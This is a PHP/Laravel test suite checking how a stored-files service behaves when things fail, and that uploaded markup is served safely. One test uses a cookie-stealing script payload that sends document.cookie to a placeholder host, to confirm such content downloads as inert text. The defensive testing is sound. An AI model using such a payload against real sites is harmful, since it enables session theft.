<?php

declare(strict_types=1);

namespace Tests\Feature\Files;

use App\Enums\Catalogue\RefusalCode;
use App\Enums\Files\StoredFileType;
use App\Models\Files\StoredFile;
use App\Services\Files\StoredFiles;
use App\Support\Files\FilesSettings;
use App\Support\Files\OpenedFile;
use App\Support\Files\StoredFileDownload;
use App\Support\Refusal;
use Illuminate\Contracts\Events\Dispatcher;
use Illuminate\Support\Facades\DB;
use Tests\Support\FakeActorContext;

/**
 * Stored files when something fails, and what a record of one says (docs/design.md SEC-4, SEC-17, AUD-9,
 * API-3; decision 51 of the plan): a change whose record cannot be written after the put leaves nothing
 * at the provider; a put the guard discards as late is removed again; what no record names is listed for
 * an admin and nothing else; a provider's own words, which name the server's folders, go to the log and
 * never to the caller; a record that holds files is not deleted until its part removes them; a file kept
 * encrypted has no fingerprint of its plain bytes in its row or its audit entry; and markup sent to a
 * text purpose is kept as text and only ever served as a download a browser will not run.
 */
final class StoredFilesUnderFailureTest extends FilesTestCase
{
    public function test_a_change_whose_record_cannot_be_written_after_the_put_leaves_nothing_at_the_provider(): void
    {
        $person = $this->people->person();
        $files = $this->app->make(StoredFiles::class);
        $this->app->make(Dispatcher::class)->listen('eloquent.saving: '.StoredFile::class, static function (): never {
            throw new \RuntimeException('The record cannot be written.');
        });

        $failure = null;
        try {
            DB::transaction(fn (): mixed => $files->keep(self::PICTURES, $person, $this->stream($this->picture())));
        } catch (\RuntimeException $failed) {
            $failure = $failed->getMessage();
        }

        $this->assertSame('The record cannot be written.', $failure);
        $this->assertSame([], $this->folderFiles(), 'The file put before the record failed is removed with the rollback.');
    }

    public function test_a_put_the_guard_discards_as_late_is_removed_again_and_nothing_is_recorded(): void
    {
        $person = $this->people->person();
        $before = DB::table('stored_files')->count();
        $this->settings->set(FilesSettings::TRANSFER_SECONDS, 0);

        $late = $this->keep(self::PICTURES, $person, $this->picture());

        $this->assertInstanceOf(Refusal::class, $late);
        $this->assertSame(RefusalCode::Unavailable, $late->code);
        $this->assertSame([], $this->folderFiles(), 'What the provider stored of a put the guard discarded is removed.');
        $this->assertSame($before, DB::table('stored_files')->count());
    }

    public function test_an_admin_is_told_each_object_no_record_names_and_nothing_is_changed(): void
    {
        $person = $this->people->person();
        $kept = $this->kept(self::PICTURES, $person, $this->picture());
        mkdir($this->folder.'/ab/cd', 0o700, true);
        file_put_contents($this->folder.'/ab/cd/left', 'a put whose change never committed');

        $listed = $this->app->make(StoredFiles::class)->unrecorded($this->installed($this->storage->name()));
        [$exitCode, $output] = $this->runCommand('mh:files:unrecorded');

        $this->assertSame(['ab/cd/left'], $listed);
        $this->assertSame(1, $exitCode);
        $this->assertStringContainsString("{$this->storage->name()}: 1 object(s) no record names.\n  ab/cd/left\n", $output);
        $this->assertStringNotContainsString($kept->location, $output);
        $this->assertSame($this->sorted([$kept->location, 'ab/cd/left']), $this->sorted($this->folderFiles()), 'Nothing is removed.');
    }

    public function test_a_providers_own_refusal_naming_the_servers_folders_goes_to_the_log_and_never_to_the_caller(): void
    {
        $person = $this->people->person();
        $kept = $this->kept(self::PICTURES, $person, $this->picture());
        rename($this->folder, $this->folder.'-moved');
        $files = $this->app->make(StoredFiles::class);

        $keep = $this->keep(self::PICTURES, $person, $this->picture());
        $open = $files->open(self::PICTURES, $person, $kept->public_id);
        rename($this->folder.'-moved', $this->folder);

        foreach (['keep' => $keep, 'open' => $open] as $call => $answer) {
            $this->assertInstanceOf(Refusal::class, $answer, $call);
            $this->assertSame(RefusalCode::Unavailable, $answer->code, $call);
            $this->assertStringNotContainsString($this->folder, $answer->message.' '.$answer->devMessage, "{$call}: the server's folders are not handed to the caller.");
        }
        $logged = array_values(array_filter($this->log->entries(), static fn (array $entry): bool => $entry['message'] === 'The storage provider refused'));
        $this->assertNotSame([], $logged);
        $this->assertSame($this->storage->name(), $logged[0]['context']['provider']);
        $this->assertStringContainsString($this->folder, (string) $logged[0]['context']['reason'], 'The provider\'s own words are in the log, for the server\'s people.');
    }

    public function test_a_record_that_holds_files_is_not_deleted_until_its_part_removes_them(): void
    {
        $person = $this->people->person();
        $picture = $this->kept(self::PICTURES, $person, $this->picture());
        $paper = $this->kept(self::PAPERS, $person, '%PDF-1.7 '.random_bytes(64));
        $files = $this->app->make(StoredFiles::class);

        $refused = null;
        try {
            DB::transaction(static fn (): ?bool => $person->delete());
        } catch (\LogicException $mistake) {
            $refused = $mistake->getMessage();
        }
        $removed = DB::transaction(static fn (): int => $files->removeAllOf(self::PICTURES, $person) + $files->removeAllOf(self::PAPERS, $person));
        $this->workAll();

        $this->assertSame('A Person that holds 2 stored files is not deleted: its part removes them first, with StoredFiles::removeAllOf().', $refused);
        $this->assertSame(2, $removed);
        $this->assertSame(0, DB::table('stored_files')->whereIn('id', [$picture->id, $paper->id])->count());
        $this->assertSame([], $this->folderFiles(), 'The bytes leave the disk once the removal commits.');
        $this->assertInstanceOf(Refusal::class, $files->open(self::PICTURES, $person, $picture->public_id));
    }

    public function test_a_file_kept_encrypted_has_no_plain_fingerprint_in_its_row_or_its_audit_entry(): void
    {
        $person = $this->people->person();
        $bytes = '%PDF-1.7 a paper only its owner may read '.random_bytes(64);
        $plain = $this->picture();

        $paper = $this->kept(self::PAPERS, $person, $bytes);
        $picture = $this->kept(self::PICTURES, $person, $plain);
        $entry = DB::table('audit_entries')->where('record_public_id', $paper->public_id)->orderByDesc('sequence')->first();
        $opened = $this->app->make(StoredFiles::class)->open(self::PAPERS, $person, $paper->public_id);

        $this->assertNull($paper->sha256);
        $this->assertNull(DB::table('stored_files')->where('id', $paper->id)->value('sha256'));
        $this->assertNotNull($entry);
        $this->assertStringNotContainsString(hash('sha256', $bytes), (string) json_encode($entry), 'The audit trail cannot confirm a guessed document.');
        $this->assertSame(hash('sha256', $plain), $picture->sha256, 'A file kept as it is keeps its fingerprint.');
        $this->assertInstanceOf(OpenedFile::class, $opened);
        $this->assertSame($bytes, $opened->contents(), 'The sealed stream proves the bytes in its place.');
    }

    public function test_markup_sent_to_a_text_purpose_is_kept_as_text_and_served_only_as_a_download_a_browser_will_not_run(): void
    {
        $person = $this->people->person();
        $page = "\u{FEFF}  <!DOCTYPE html><html><body><script>document.location='https://example.test/'+document.cookie</script></body></html>\n";

        $file = $this->kept(self::PAPERS, $person, $page);
        $download = $this->app->make(StoredFiles::class)->download(self::PAPERS, $person, $file->public_id, 'notes');
        $this->assertInstanceOf(StoredFileDownload::class, $download);
        $response = $download->toResponse(request());
        ob_start();
        $response->sendContent();
        $body = (string) ob_get_clean();

        $this->assertSame(StoredFileType::Text, $file->file_type);
        $this->assertSame('text/plain; charset=utf-8', $response->headers->get('Content-Type'));
        $this->assertSame('nosniff', $response->headers->get('X-Content-Type-Options'));
        $this->assertSame('attachment; filename=notes.txt', $response->headers->get('Content-Disposition'));
        $this->assertStringContainsString('sandbox', (string) $response->headers->get('Content-Security-Policy'));
        $this->assertStringContainsString('no-store', (string) $response->headers->get('Cache-Control'));
        $this->assertSame($page, $body);
    }

    /**
     * A list in byte order.
     *
     * @param  list<string>  $names  The list.
     * @return list<string>
     */
    private function sorted(array $names): array
    {
        sort($names, SORT_STRING);

        return $names;
    }

    /**
     * Let a worker take every job of this test's queue that is due now, until none is.
     */
    private function workAll(): void
    {
        $taken = 0;
        while (DB::table('jobs')->where('queue', $this->queue)->whereNull('reserved_at')->count() > 0) {
            [$exitCode, $output] = $this->runCommand('queue:work', ['--queue' => $this->queue, '--once' => true, '--sleep' => 0, '--tries' => 0]);
            $this->assertSame(0, $exitCode, $output);
            $taken++;
            $this->assertLessThan(20, $taken, 'The queue drains.');
        }
        $this->actors->actAs(FakeActorContext::person());
    }
}
